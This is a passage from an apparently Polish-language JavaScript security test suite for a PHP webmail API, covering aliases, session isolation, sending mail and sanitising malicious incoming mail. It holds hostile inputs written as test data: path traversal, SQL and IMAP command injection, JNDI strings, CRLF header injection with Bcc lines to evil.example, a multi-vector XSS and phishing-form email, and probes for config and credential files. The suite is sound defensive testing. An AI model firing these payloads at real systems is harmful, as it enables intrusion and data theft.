    assert.deepEqual((await jarek.req('GET', '/api/accounts')).data.find(a => a.id === accA.id).aliases.map(a => a.email), [al], 'nieudane zapisy nic nie zmieniły');
  });
  test('wysyłka z aliasu: nagłówek Od to alias, nieznany adres nadawcy odrzucony, cudze skrzynki i obce domeny też', async () => {
    const subj = `Z aliasu ${RUN}`;
    const fd = new FormData(); fd.append('to', B.user); fd.append('subject', subj); fd.append('text', 'x'); fd.append('from', al);
    const r = await jarek.req('POST', `/api/accounts/${accA.id}/send`, { form: fd });
    assert.equal(r.status, 200, JSON.stringify(r.data));
    const got = await waitFor(async () => (await intruz.req('GET', `/api/accounts/1/messages?folder=INBOX`)).data.messages.find(m => m.subject === subj), 12000);
    assert.equal(got.from[0].address, al);
    for (const from of [`nieznany-${RUN}@test.local`, 'ofiara@example.com', B.user, `${al}\r\nBcc: x@evil.example`]) {
      const f2 = new FormData(); f2.append('to', B.user); f2.append('subject', 'x'); f2.append('text', 'x'); f2.append('from', from);
      assert.equal((await jarek.req('POST', `/api/accounts/${accA.id}/send`, { form: f2 })).status, 400, from);
    }
    const f3 = new FormData(); f3.append('to', B.user); f3.append('subject', `Z glownej ${RUN}`); f3.append('text', 'x'); f3.append('from', A.user);
    assert.equal((await jarek.req('POST', `/api/accounts/${accA.id}/send`, { form: f3 })).status, 200);
  });
  test('cudza sesja nie może użyć aliasów ani zmienić szablonów skrzynki alice', async () => {
    const fd = new FormData(); fd.append('to', A.user); fd.append('subject', 'x'); fd.append('text', 'x'); fd.append('from', al);
    assert.equal((await intruz.req('POST', `/api/accounts/1/send`, { form: fd })).status, 400, 'alias alice nie działa w sesji boba');
    assert.equal((await intruz.req('PUT', `/api/accounts/2`, { json: { aliases: [] } })).status, 404);
  });
  test('szablony: zapis, oczyszczanie znaków sterujących, limity', async () => {
    const r = await put({ templates: [{ name: 'Cennik', text: 'Dzień dobry,\n\nsesja od 500 zł.\u0000\u202e' }, { name: '', text: '' }] });
    assert.equal(r.status, 200);
    assert.equal(r.data.templates.length, 1);
    assert.equal(r.data.templates[0].text, 'Dzień dobry,\n\nsesja od 500 zł.');
    assert.equal((await put({ templates: [{ name: '', text: 'bez nazwy' }] })).status, 400);
    assert.equal((await put({ templates: Array.from({ length: 31 }, (_, i) => ({ name: 'n' + i, text: 't' })) })).status, 400);
    assert.equal((await put({ templates: 'x' })).status, 400);
    assert.equal((await put({ display_name: 'Alice' })).data.templates.length, 1, 'zapis innych ustawień nie kasuje szablonów i aliasów');
    assert.equal((await put({ aliases: [], templates: [] })).data.aliases.length, 0);
  });
});

// =====================================================================================
describe('Test ofensywny: wrogie dane na każdym endpoincie (bez 5xx, bez wycieków, bez wylogowania)', () => {
  const LEAK = /(Warning:|Notice:|Deprecated:|Fatal error|Stack trace|Uncaught|\.php on line|\/var\/www|PDOException|SQLSTATE)/i;
  const PAY = ['', '0', '-1', '9'.repeat(25), '1e9', '../../../etc/passwd', 'INBOX\r\nA1 LOGOUT', "x' OR '1'='1", '%00', '\u0000', 'A'.repeat(4000), '{}', '[]', '😀'.repeat(40), '*', 'INBOX.', '"', '\\', '{4}', ')(', '<script>alert(1)</script>', '${jndi:ldap://x}', '\u202e\u200b'];
  let fz;
  before(async () => { fz = new Client(S.base); assert.equal((await fz.login(A.user, A.pass)).status, 200); });
  const check = (r, what) => {
    assert.ok(r.status < 500, `${what}: status ${r.status} ${Buffer.isBuffer(r.data) ? r.data.toString().slice(0, 200) : JSON.stringify(r.data).slice(0, 200)}`);
    assert.notEqual(r.status, 401, `${what}: nie wolno wylogować sesji`);
    const body = Buffer.isBuffer(r.data) ? r.data.toString('utf8') : JSON.stringify(r.data);
    assert.ok(!LEAK.test(body), `${what}: wyciek szczegółów: ${body.slice(0, 200)}`);
    assert.ok(!r.headers.get('x-powered-by'), `${what}: X-Powered-By`);
  };
  const enc = encodeURIComponent;

  test('parametry zapytań (GET): każdy parametr każdego endpointu z każdym wrogim ładunkiem', async () => {
    const base = { folder: 'INBOX', q: '', page: '1', uid: '1', threads: '1', images: '', view: '' };
    const routes = [
      ['/api/accounts/1/messages', ['folder', 'q', 'page', 'threads']],
      ['/api/accounts/1/messages/1', ['folder']],
      ['/api/accounts/1/messages/1/body', ['folder', 'images']],
      ['/api/accounts/1/messages/1/attachments/1', ['folder', 'view']],
      ['/api/accounts/1/thread', ['folder', 'uid']],
      ['/api/accounts/1/folders', []], ['/api/accounts/1/contacts', []], ['/api/accounts/1/quota', []], ['/api/me', []], ['/api/accounts', []], ['/api/public', []],
    ];
    let n = 0;
    for (const [path, params] of routes) {
      for (const prm of params) {
        for (const v of PAY) {
          const q = Object.entries({ ...base, [prm]: v }).filter(([k]) => params.includes(k)).map(([k, x]) => `${k}=${enc(x)}`).join('&');
          check(await fz.req('GET', path + (q ? '?' + q : '')), `GET ${path} ${prm}=${JSON.stringify(v).slice(0, 40)}`); n++;
        }
        for (const form of [`${prm}[]=a`, `${prm}[a]=b`, `${prm}[][]=1`]) {                     // tablice w parametrach zamiast tekstu
          const rest = Object.entries(base).filter(([k]) => params.includes(k) && k !== prm).map(([k, x]) => `${k}=${enc(x)}`).join('&');
          check(await fz.req('GET', `${path}?${form}${rest ? '&' + rest : ''}`), `GET ${path} ${form}`); n++;
        }
      }
      for (const seg of ['abc', '0', '-1', '99999999999999999999', '%00', '..%2f..%2fetc%2fpasswd', '1;2', '1%0d%0aX: y']) {   // wrogie identyfikatory w ścieżce
        check(await fz.req('GET', path.replace('/messages/1', `/messages/${seg}`).replace('/attachments/1', `/attachments/${seg}`).replace('/accounts/1', `/accounts/${seg}`)), `GET ścieżka ${seg}`); n++;
      }
    }
    assert.ok(n > 300);
    assert.equal((await fz.req('GET', '/api/me')).status, 200);
  });

  test('ciała JSON i formularzy (POST/PUT): zły kształt, typy, rozmiary, zagnieżdżenie', async () => {
    const deep = (d) => { let x = 'x'; for (let i = 0; i < d; i++) x = [x]; return x; };
    const bodies = [
      { raw: '{"uids":', ct: 'application/json' }, { raw: 'null', ct: 'application/json' }, { raw: '[]', ct: 'application/json' }, { raw: '"str"', ct: 'application/json' }, { raw: '123', ct: 'application/json' },
      { raw: '', ct: 'application/json' }, { raw: '\u0000\u0001', ct: 'application/json' }, { raw: 'uids=1&folder=INBOX', ct: 'application/x-www-form-urlencoded' }, { raw: '<xml/>', ct: 'text/xml' },
      { raw: JSON.stringify({ uids: deep(2000), folder: 'INBOX' }), ct: 'application/json' },
      { raw: JSON.stringify({ uids: 'x', folder: 'INBOX' }), ct: 'application/json' }, { raw: JSON.stringify({ uids: [1, 'a', null, [1], {}], folder: 'INBOX' }), ct: 'application/json' },
      { raw: JSON.stringify({ uids: Array(1001).fill(4000001), folder: 'INBOX' }), ct: 'application/json' },
      { raw: JSON.stringify({ uids: [4000001], folder: ['INBOX'], target: { a: 1 }, add: [{}], remove: 'x' }), ct: 'application/json' },
      { raw: JSON.stringify({ uids: [4000001], folder: 'INBOX', target: '../../x' }), ct: 'application/json' },
      { raw: JSON.stringify({ uids: [4000001], folder: 'INBOX\r\nA2 DELETE INBOX', add: ['\\Seen\r\nA3 NOOP'] }), ct: 'application/json' },
      { raw: JSON.stringify({ display_name: ['x'], save_sent: 'maybe', signature: { a: 1 }, aliases: [[], null, 5, 'x'], templates: [{ name: ['x'] }] }), ct: 'application/json' },
      { raw: JSON.stringify({ display_name: 'A'.repeat(3 * 1024 * 1024) }), ct: 'application/json' },
    ];
    let n = 0;
    for (const path of ['/api/accounts/1/flags', '/api/accounts/1/move', '/api/accounts/1/delete', '/api/accounts/1/send']) {
      for (const b of bodies) {
        const r = await fetch(S.base + 'api.php?r=' + enc(path.slice(4)), { method: 'POST', headers: { cookie: fz.cookie, 'x-csrf-token': fz.csrf, 'content-type': b.ct }, body: b.raw });
        const data = Buffer.from(await r.arrayBuffer()).toString('utf8');
        assert.ok(r.status < 500, `POST ${path} ${b.raw.slice(0, 40)}: ${r.status} ${data.slice(0, 200)}`);
        assert.notEqual(r.status, 401); assert.ok(!LEAK.test(data), data.slice(0, 200)); n++;
      }
    }
    for (const b of bodies.slice(0, 17)) {
      const r = await fetch(S.base + 'api.php?r=' + enc('/accounts/1'), { method: 'PUT', headers: { cookie: fz.cookie, 'x-csrf-token': fz.csrf, 'content-type': b.ct }, body: b.raw });
      const data = Buffer.from(await r.arrayBuffer()).toString('utf8');
      assert.ok(r.status < 500 && r.status !== 401 && !LEAK.test(data), `PUT: ${r.status} ${data.slice(0, 200)}`); n++;
    }
    assert.ok(n > 80);
    assert.equal((await fz.req('GET', '/api/me')).status, 200);
  });

  test('wysyłka: wrogie pola formularza (adresy, temat, nadawca, HTML) nie psują sesji ani nagłówków', async () => {
    const hostile = ['a@b.c\r\nBcc: x@evil.example', '<a@b.c>,,,;;', '"' + 'x'.repeat(5000) + '"@x.y', 'a@b', '@', '\u0000@x.y', ' '.repeat(100), 'x@y.z, '.repeat(150)];
    for (const to of hostile) {
      const fd = new FormData(); fd.append('to', to); fd.append('subject', 'x\r\nBcc: y@evil.example'); fd.append('text', 'x'); fd.append('from', to);
      check(await fz.req('POST', '/api/accounts/1/send', { form: fd }), `send to=${to.slice(0, 30)}`);
    }
    const fd = new FormData(); fd.append('to', B.user); fd.append('subject', 's'); fd.append('html', '<img src=x onerror=alert(1)><script>alert(2)</script>'.repeat(2000)); fd.append('text', 'x');
    fd.append('inReplyTo', '<a@b>\r\nBcc: z@evil.example'); fd.append('references', '<a@b> <c@d>\r\nX: y'); fd.append('fwdFolder', '../../etc'); fd.append('fwdUid', '1');
    check(await fz.req('POST', '/api/accounts/1/send', { form: fd }), 'send html');
    assert.equal((await fz.req('GET', '/api/me')).status, 200);
  });

  test('bez sesji i z uszkodzonym ciasteczkiem: zawsze 401, nigdy 5xx; CORS i metody egzotyczne', async () => {
    const jar = ['', '__Host-jmail_sid=', '__Host-jmail_sid=' + 'A'.repeat(8000), '__Host-jmail_sid=%00%ff', '__Host-jmail_sid=a; __Host-jmail_sid=b', '__Host-jmail_sid[]=x', 'x=y'];
    for (const cookie of jar) {
      for (const [m, path] of [['GET', '/api/me'], ['GET', '/api/accounts'], ['GET', '/api/accounts/1/messages'], ['POST', '/api/accounts/1/send'], ['GET', '/api/accounts/1/thread?folder=INBOX&uid=1'], ['GET', '/api/accounts/1/quota']]) {
        const r = await fetch(S.base + 'api.php?r=' + enc(path.slice(4).split('?')[0]) + (path.includes('?') ? '&' + path.split('?')[1] : ''), { method: m, headers: cookie ? { cookie } : {} });
        const t = await r.text();
        assert.ok(m === 'POST' ? [401, 403].includes(r.status) : r.status === 401, `${m} ${path} cookie=${cookie.slice(0, 30)} -> ${r.status}`);   // POST bez tokenu CSRF: 403, i tak odmowa
        assert.ok(!LEAK.test(t));
      }
    }
    const r = await fetch(S.base + 'api.php?r=%2Fme', { headers: { origin: 'https://evil.example', cookie: fz.cookie } });
    assert.equal(r.headers.get('access-control-allow-origin'), null, 'brak CORS');
    for (const m of ['OPTIONS', 'HEAD', 'DELETE', 'PATCH', 'PUT']) {
      const x = await fetch(S.base + 'api.php?r=%2Fme', { method: m, headers: { cookie: fz.cookie, 'x-csrf-token': fz.csrf, origin: 'https://evil.example' } });
      assert.ok(x.status < 500, `${m} /me -> ${x.status}`);
      assert.equal(x.headers.get('access-control-allow-origin'), null);
    }
    const t = await fetch(S.base + 'api.php?r=' + enc('/../../config.php'), { headers: { cookie: fz.cookie } });
    assert.ok(t.status === 404 || t.status === 400 || t.status === 401, 'traversal w parametrze r: ' + t.status);
  });

  test('pliki wrażliwe i katalogi wewnętrzne nie są serwowane przez WWW', async () => {
    const paths = ['config.php', 'app/key.php', 'app/src/Auth.php', 'app/src/Api.php', 'app/', 'data/', 'data/.htaccess', '.htaccess', 'composer.json', 'app/vendor/autoload.php',
      'INSTRUKCJA.md', 'README.md', 'tests/api.test.mjs', '.env', '.git/config', 'app/views/index.html', 'install.php', 'app/src/../key.php', 'app%2fkey.php', 'config.php%00.txt', 'config.php/', 'config.php.bak', '.user.ini'];
    for (const p of paths) {
      const r = await fetch(S.base + p, { redirect: 'manual' });
      const t = await r.text();
      assert.ok([301, 302, 400, 403, 404].includes(r.status) || (r.status === 200 && !/<\?php|'setup_password'|mail_server|AES|BEGIN /.test(t) && !/jmail-[0-9a-f]{20}/.test(t)),
        `${p} -> ${r.status} ${t.slice(0, 120)}`);
      if (r.status === 200) assert.ok(!/key\.php|'turnstile_secret'|session_hours/.test(t), `${p}: ujawnia konfigurację`);
    }
  });

  test('nagłówki bezpieczeństwa na każdym typie odpowiedzi (JSON, strona, treść maila, załącznik, plik statyczny)', async () => {
    const list = (await fz.req('GET', '/api/accounts/1/messages?folder=INBOX')).data.messages;
    const uid = list[0].uid;
    const urls = ['api.php?r=%2Fme', '', 'app.js', 'style.css', 'sw.js', 'manifest.webmanifest', `api.php?r=${enc('/accounts/1/messages/' + uid + '/body')}&folder=INBOX`, `api.php?r=${enc('/accounts/1/messages/' + uid + '/attachments/1')}&folder=INBOX`];
    for (const u of urls) {
      const r = await fetch(S.base + u, { headers: { cookie: fz.cookie }, redirect: 'manual' });
      assert.equal(r.headers.get('x-content-type-options'), 'nosniff', `${u || '/'} nosniff`);
      assert.equal(r.headers.get('referrer-policy'), 'no-referrer', `${u || '/'} referrer`);
      assert.equal(r.headers.get('cross-origin-resource-policy'), 'same-origin', `${u || '/'} CORP`);
      if (!/\.(js|css|webmanifest)$/.test(u)) assert.match(r.headers.get('strict-transport-security') || '', /max-age=\d{7,}/, `${u || '/'} HSTS`);   // pliki statyczne: HSTS ustawia strona i Cloudflare
      if (u.startsWith('api.php')) assert.match(r.headers.get('cache-control') || '', /no-store/, `${u} cache`);
      await r.arrayBuffer();
    }
  });
});

// =====================================================================================
describe('Izolacja sesji (cudze skrzynki są nieosiągalne)', () => {
  test('sesja intruza widzi tylko własną skrzynkę (id 1 = bob), nie skrzynkę alice', async () => {
    const l = (await intruz.req('GET', '/api/accounts')).data;
    assert.deepEqual(l.map(a => [a.id, a.email]), [[1, B.user]]);
    assert.doesNotMatch(JSON.stringify(l), /Jarek/, 'podpis alice niewidoczny');
  });
  test('id skrzynek z cudzej sesji nie istnieją (404), żadna operacja nie dotyka skrzynki alice', async () => {
    const id = 2;
    const checks = [
      ['GET', `/api/accounts/${id}/folders`], ['GET', `/api/accounts/${id}/messages?folder=INBOX`],
      ['GET', `/api/accounts/${id}/messages/1?folder=INBOX`], ['GET', `/api/accounts/${id}/messages/1/body?folder=INBOX`],
      ['GET', `/api/accounts/${id}/messages/1/attachments/0?folder=INBOX`],
      ['POST', `/api/accounts/${id}/flags`, { folder: 'INBOX', uids: [1], add: ['\\Seen'] }],
      ['POST', `/api/accounts/${id}/move`, { folder: 'INBOX', uids: [1], target: 'trash' }],
      ['POST', `/api/accounts/${id}/delete`, { folder: 'INBOX', uids: [1] }],
      ['PUT', `/api/accounts/${id}`, { signature: 'hacked' }], ['DELETE', `/api/accounts/${id}`],
    ];
    for (const [m, u, json] of checks) {
      const r = await intruz.req(m, u, { json });
      assert.equal(r.status, 404, `${m} ${u}`);
    }
    const fd = new FormData(); fd.append('to', 'x@test.local'); fd.append('subject', 'x'); fd.append('text', 'x');
    assert.equal((await intruz.req('POST', `/api/accounts/${id}/send`, { form: fd })).status, 404);
    assert.equal((await jarek.req('GET', `/api/accounts/${accA.id}`)).status, 404); // brak takiej trasy GET
    const still = (await jarek.req('GET', '/api/accounts')).data.find(a => a.id === accA.id);
    assert.match(still.signature, /^Jarek<br ?\/?>\s*www\.test\.local$/);
  });
  test('intruz nie może odłączyć skrzynki, którą się zalogował, ani zmienić adresu nadawcy przez parametry', async () => {
    assert.equal((await intruz.req('DELETE', '/api/accounts/1')).status, 400);
    const r = await intruz.req('PUT', '/api/accounts/1', { json: { email: A.user, display_name: 'Bob' } });
    assert.equal(r.status, 200); assert.equal(r.data.email, B.user);
    assert.equal((await jarek.req('GET', '/api/accounts')).data[0].email, A.user);
  });
});

// =====================================================================================
describe('Wysyłanie i odbieranie', () => {
  let msgInB, sentMsgId;
  test('wysyłka HTML + załącznik z A do B, kopia w Wysłanych', async () => {
    const fd = new FormData();
    fd.append('to', `Bob <${B.user}>`); fd.append('subject', `Raport zażółć gęślą jaźń ${RUN}`);
    fd.append('html', '<p>Cześć <b>Bob</b>!</p><img src=x onerror=alert(1)><script>alert(2)</script>');
    fd.append('text', 'Cześć Bob!');
    fd.append('attachments[]', new Blob([Buffer.from('dane,1,2\n')], { type: 'text/csv' }), 'raport.csv');
    const r = await jarek.req('POST', `/api/accounts/${accA.id}/send`, { form: fd });
    assert.equal(r.status, 200, JSON.stringify(r.data));
    sentMsgId = r.data.messageId;
    const list = await waitFor(async () => {
      const l = await jarek.req('GET', `/api/accounts/${accB.id}/messages?folder=INBOX`);
      return l.data.messages?.find(m => m.subject === `Raport zażółć gęślą jaźń ${RUN}`) && l;
    });
    msgInB = list.data.messages.find(m => m.subject === `Raport zażółć gęślą jaźń ${RUN}`);
    assert.equal(msgInB.seen, false); assert.equal(msgInB.attachments, true);
    assert.equal(msgInB.from[0].address, A.user);
    assert.match(msgInB.snippet, /Cześć/);
    const sent = await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=Sent`);
    assert.ok(sent.data.messages.some(m => m.subject === `Raport zażółć gęślą jaźń ${RUN}`));
  });
  test('wysłany HTML jest oczyszczony (brak skryptów i onerror w wychodzącym mailu)', async () => {
    const raw = execFileSync('bash', ['-c', 'grep -rlF -- "$1" /var/vmail/test.local/bob/Maildir/ | head -1 | xargs cat', '_', sentMsgId]).toString();
    assert.ok(raw.length > 100, 'nie znaleziono wysłanej wiadomości');
    assert.doesNotMatch(raw, /<script/i); assert.doesNotMatch(raw, /onerror/i);
    assert.match(raw, /^From: (("?[^"<\r\n]*"? <alice@test\.local>)|alice@test\.local)\s*$/m);
    assert.doesNotMatch(raw, /ceo@bank/);
    assert.match(raw, /^Message-ID: <[0-9a-f-]+@test\.local>/m);
  });
  test('otwarcie wiadomości: treść, nadawca, załącznik; GET nie zmienia stanu, POST oznacza jako przeczytaną', async () => {
    const r = await jarek.req('GET', `/api/accounts/${accB.id}/messages/${msgInB.uid}?folder=INBOX`);
    assert.equal(r.status, 200); assert.equal(r.data.seen, false);
    const l0 = await jarek.req('GET', `/api/accounts/${accB.id}/messages?folder=INBOX`);
    assert.equal(l0.data.messages.find(m => m.uid === msgInB.uid).seen, false, 'GET nie może oznaczać jako przeczytane');
    await jarek.req('POST', `/api/accounts/${accB.id}/flags`, { json: { folder: 'INBOX', uids: [msgInB.uid], add: ['\\Seen'] } });
    assert.equal(r.data.attachments.length, 1); assert.equal(r.data.attachments[0].filename, 'raport.csv');
    const att = await jarek.req('GET', `/api/accounts/${accB.id}/messages/${msgInB.uid}/attachments/${r.data.attachments[0].idx}?folder=INBOX`);
    assert.equal(att.data.toString(), 'dane,1,2\n');
    assert.equal(att.headers.get('content-type'), 'application/octet-stream');
    assert.match(att.headers.get('content-disposition'), /^attachment;/);
    const l = await jarek.req('GET', `/api/accounts/${accB.id}/messages?folder=INBOX`);
    assert.equal(l.data.messages.find(m => m.uid === msgInB.uid).seen, true);
  });
  test('odpowiedź: In-Reply-To/References i flaga \\Answered', async () => {
    const orig = (await jarek.req('GET', `/api/accounts/${accB.id}/messages/${msgInB.uid}?folder=INBOX`)).data;
    const fd = new FormData();
    fd.append('to', A.user); fd.append('subject', 'Re: ' + orig.subject); fd.append('text', 'Dzięki!'); fd.append('html', '<p>Dzięki!</p>');
    fd.append('inReplyTo', orig.messageId); fd.append('references', orig.messageId);
    fd.append('replyFolder', 'INBOX'); fd.append('replyUid', String(msgInB.uid));
    assert.equal((await jarek.req('POST', `/api/accounts/${accB.id}/send`, { form: fd })).status, 200);
    const got = await waitFor(async () => (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data.messages.find(m => m.subject === 'Re: ' + `Raport zażółć gęślą jaźń ${RUN}`));
    const full = (await jarek.req('GET', `/api/accounts/${accA.id}/messages/${got.uid}?folder=INBOX`)).data;
    assert.deepEqual(full.references, [orig.messageId]);
    const l = await jarek.req('GET', `/api/accounts/${accB.id}/messages?folder=INBOX`);
    assert.equal(l.data.messages.find(m => m.uid === msgInB.uid).answered, true);
  });
  test('przekazanie dalej dołącza załączniki oryginału', async () => {
    const fd = new FormData();
    fd.append('to', A.user); fd.append('subject', `Fwd: Raport ${RUN}`); fd.append('text', 'patrz niżej');
    fd.append('fwdFolder', 'INBOX'); fd.append('fwdUid', String(msgInB.uid));
    assert.equal((await jarek.req('POST', `/api/accounts/${accB.id}/send`, { form: fd })).status, 200);
    const got = await waitFor(async () => (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data.messages.find(m => m.subject === `Fwd: Raport ${RUN}`));
    const full = (await jarek.req('GET', `/api/accounts/${accA.id}/messages/${got.uid}?folder=INBOX`)).data;
    assert.equal(full.attachments[0].filename, 'raport.csv');
  });
  test('wstrzyknięcie nagłówków w temacie/adresach jest neutralizowane', async () => {
    const fd = new FormData();
    fd.append('to', A.user); fd.append('subject', `Atak ${RUN}\r\nBcc: ofiara@test.local\r\nX-Evil: 1`); fd.append('text', 'x');
    assert.equal((await jarek.req('POST', `/api/accounts/${accB.id}/send`, { form: fd })).status, 200);
    await sleep(1500);
    const raw = execFileSync('bash', ['-c', `grep -rl "Atak ${RUN}" /var/vmail/test.local/alice/Maildir/ | head -1 | xargs cat`]).toString();
    assert.ok(raw.includes(RUN), 'nie znaleziono wiadomości testowej');
    assert.doesNotMatch(raw, /^Bcc:/m); assert.doesNotMatch(raw, /^X-Evil:/m);
    const bad = new FormData(); bad.append('to', 'a@test.local\r\nBcc: x@y.z'); bad.append('text', 'x');
    assert.equal((await jarek.req('POST', `/api/accounts/${accB.id}/send`, { form: bad })).status, 400);
  });
  test('kilka załączników naraz oraz pojedynczy plik bez []', async () => {
    const fd = new FormData();
    fd.append('to', B.user); fd.append('subject', `Wiele plikow ${RUN}`); fd.append('text', 'x');
    fd.append('attachments[]', new Blob(['AAA'], { type: 'text/plain' }), 'a.txt');
    fd.append('attachments[]', new Blob(['BBB'], { type: 'text/plain' }), 'b.txt');
    fd.append('attachments[]', new Blob([Buffer.from([0x89, 0x50, 0x4e, 0x47])], { type: 'image/png' }), 'zażółć.png');
    assert.equal((await jarek.req('POST', `/api/accounts/${accA.id}/send`, { form: fd })).status, 200);
    const one = new FormData();
    one.append('to', B.user); one.append('subject', `Jeden plik ${RUN}`); one.append('text', 'x');
    one.append('attachments', new Blob(['CCC'], { type: 'text/plain' }), 'c.txt');
    assert.equal((await jarek.req('POST', `/api/accounts/${accA.id}/send`, { form: one })).status, 200);
    const m = await waitFor(async () => (await jarek.req('GET', `/api/accounts/${accB.id}/messages?folder=INBOX`)).data.messages.find(x => x.subject === `Wiele plikow ${RUN}`));
    const full = (await jarek.req('GET', `/api/accounts/${accB.id}/messages/${m.uid}?folder=INBOX`)).data;
    assert.deepEqual(full.attachments.map(a => a.filename), ['a.txt', 'b.txt', 'zażółć.png']);
    const b = await jarek.req('GET', `/api/accounts/${accB.id}/messages/${m.uid}/attachments/${full.attachments[1].idx}?folder=INBOX`);
    assert.equal(b.data.toString(), 'BBB');
    const m2 = await waitFor(async () => (await jarek.req('GET', `/api/accounts/${accB.id}/messages?folder=INBOX`)).data.messages.find(x => x.subject === `Jeden plik ${RUN}`));
    assert.equal(m2.attachments, true);
  });
  test('walidacja odbiorców', async () => {
    for (const to of ['', 'nie-adres', 'a@b', '"x" <y>']) {
      const fd = new FormData(); fd.append('to', to); fd.append('text', 'x');
      assert.equal((await jarek.req('POST', `/api/accounts/${accA.id}/send`, { form: fd })).status, 400, to);
    }
  });
  test('limit rozmiaru załączników', async () => {
    const fd = new FormData(); fd.append('to', B.user); fd.append('text', 'x');
    fd.append('attachments[]', new Blob([Buffer.alloc(26 * 1024 * 1024)]), 'duzy.bin');
    assert.equal((await jarek.req('POST', `/api/accounts/${accA.id}/send`, { form: fd })).status, 413);
  });
});

// =====================================================================================
describe('Złośliwe wiadomości przychodzące (XSS, śledzenie)', () => {
  let uid;
  const EVIL = [
    'From: "<img src=x onerror=alert(1)>" <evil@test.local>',
    `To: ${A.user}`,
    'Subject: =?UTF-8?B?' + Buffer.from(`<script>alert("temat")</script> Faktura ${RUN}`).toString('base64') + '?=',
    'MIME-Version: 1.0',
    'Content-Type: multipart/mixed; boundary="XX"',
    '',
    '--XX',
    'Content-Type: text/html; charset=utf-8',
    '',
    `<html><head><meta http-equiv="refresh" content="0;url=https://evil.example"><base href="https://evil.example/">
<style>@import url(https://evil.example/x.css); body{background:url(https://evil.example/bg.png)}</style>
<script>alert('xss')</script></head><body onload="alert(1)">
<p>Tekst</p><img src="https://tracker.example/pixel.gif?u=1" width=1 height=1><img src="/api/accounts/1/messages/1?folder=INBOX"><img src="//evil.example/p.gif"><a href="/api/logout">rel</a><table background="javascript:alert(11)"><tr><td>t</td></tr></table>
<img src=x onerror="alert(2)"><svg onload=alert(3)><circle r=5></circle></svg>
<a href="javascript:alert(4)">klik</a><a href="data:text/html,<script>alert(5)</script>">d</a><a href="https://ok.example/">ok</a>
<iframe src="https://evil.example"></iframe><object data="x.swf"></object><embed src="x">
<form action="https://evil.example/steal"><input name=p type=password><button>Zaloguj</button></form>
<div style="width:expression(alert(6))">css</div><math><mtext><table><mglyph><style><img src=x onerror=alert(7)></style></mglyph></table></mtext></math>
<noscript><p title="</noscript><img src=x onerror=alert(8)>"></noscript>
</body></html>`,
    '--XX',
    'Content-Type: text/html; name="faktura.html"',
    'Content-Disposition: attachment; filename="fak\\"tura\r\nX-Injected: 1.html"',
    '',
    '<script>alert(9)</script>',
    '--XX',
    'Content-Type: image/svg+xml; name="logo.svg"',
    'Content-Disposition: attachment; filename="logo.svg"',
    '',
    '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(10)"></svg>',
    '--XX--', '',
  ].join('\r\n');

  test('wiadomość trafia na listę (temat i nadawca jako zwykły tekst w JSON)', async () => {
    await inject(A.user, EVIL);
    const m = await waitFor(async () => (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data.messages.find(x => x.subject.includes(`Faktura ${RUN}`)));
    uid = m.uid;
    assert.equal(m.subject, `<script>alert("temat")</script> Faktura ${RUN}`); // frontend wstawia przez textContent
  });
  test('treść HTML: brak skryptów, zdarzeń, javascript:, ramek, formularzy, meta, base', async () => {
    const r = await jarek.req('GET', `/api/accounts/${accA.id}/messages/${uid}/body?folder=INBOX`);
    const html = r.data.toString();
    const body = html.slice(html.indexOf('<body>'));
    assert.match(body, /Tekst/); assert.match(body, /https:\/\/ok\.example/);
    // analiza prawdziwym parserem HTML (tak jak zrobi to przeglądarka)
    const { parseDocument, DomUtils } = await import('htmlparser2');
    const doc = parseDocument(body);
    const els = DomUtils.findAll(() => true, doc.children);
    const FORBIDDEN = ['script', 'iframe', 'object', 'embed', 'form', 'input', 'button', 'meta', 'base', 'svg', 'math', 'noscript', 'link', 'frame', 'textarea', 'select'];
    for (const el of els) {
      assert.ok(!FORBIDDEN.includes(el.name), 'zakazany tag: ' + el.name);
      for (const [k, v] of Object.entries(el.attribs)) {
        assert.ok(!/^on/i.test(k), `atrybut zdarzenia ${k} w <${el.name}>`);
        if (['href', 'src', 'background'].includes(k)) assert.ok(/^(https?:\/\/|mailto:|tel:|data:image\/)/i.test(v.trim()), `${k}=${v}`);
      }
      if (el.name === 'a' && el.attribs.href) { assert.match(el.attribs.rel || '', /noopener/); assert.match(el.attribs.rel || '', /noreferrer/); }
    }
    const styles = els.filter(e => e.name === 'style').map(e => DomUtils.textContent(e)).join('');
    assert.doesNotMatch(styles, /@import|<\/style/i);
    assert.doesNotMatch(body, /expression\s*\(/i);
    assert.match(body, /<a href="https:\/\/ok\.example\/"[^>]*rel="[^"]*noopener/);
  });
  test('treść HTML: restrykcyjna CSP (brak skryptów, zewnętrzne obrazy zablokowane domyślnie)', async () => {
    const r = await jarek.req('GET', `/api/accounts/${accA.id}/messages/${uid}/body?folder=INBOX`);
    const csp = r.headers.get('content-security-policy');
    assert.match(csp, /default-src 'none'/); assert.match(csp, /script-src 'none'/);
    assert.match(csp, /img-src data:(;|$)/); assert.doesNotMatch(csp, /img-src[^;]*https/);
    assert.match(csp, /form-action 'none'/); assert.match(csp, /frame-ancestors 'self'/);
    const r2 = await jarek.req('GET', `/api/accounts/${accA.id}/messages/${uid}/body?folder=INBOX&images=1`);
    assert.match(r2.headers.get('content-security-policy'), /img-src data: https: http:/);
    assert.doesNotMatch(r2.headers.get('content-security-policy'), /script-src (?!'none')/);
  });
  test('wiadomość raportuje obrazy zewnętrzne (do paska "Pokaż obrazy")', async () => {
    const r = await jarek.req('GET', `/api/accounts/${accA.id}/messages/${uid}?folder=INBOX`);
    assert.equal(r.data.remoteImages, true);
  });
  test('złośliwe załączniki: HTML i SVG zawsze do pobrania, bez wstrzyknięcia nagłówków', async () => {
    const meta = (await jarek.req('GET', `/api/accounts/${accA.id}/messages/${uid}?folder=INBOX`)).data;
    for (const a of meta.attachments) {
      const r = await jarek.req('GET', `/api/accounts/${accA.id}/messages/${uid}/attachments/${a.idx}?folder=INBOX&view=1`);
      assert.equal(r.headers.get('content-type'), 'application/octet-stream', a.filename);
      assert.match(r.headers.get('content-disposition'), /^attachment;/);
      assert.equal(r.headers.get('x-injected'), null);
      assert.match(r.headers.get('content-security-policy'), /sandbox/);
      assert.equal(r.headers.get('x-content-type-options'), 'nosniff');
    }
  });
});

// =====================================================================================
describe('Operacje na wiadomościach', () => {
  test('kodowanie ISO-8859-2 / quoted-printable w podglądzie', async () => {
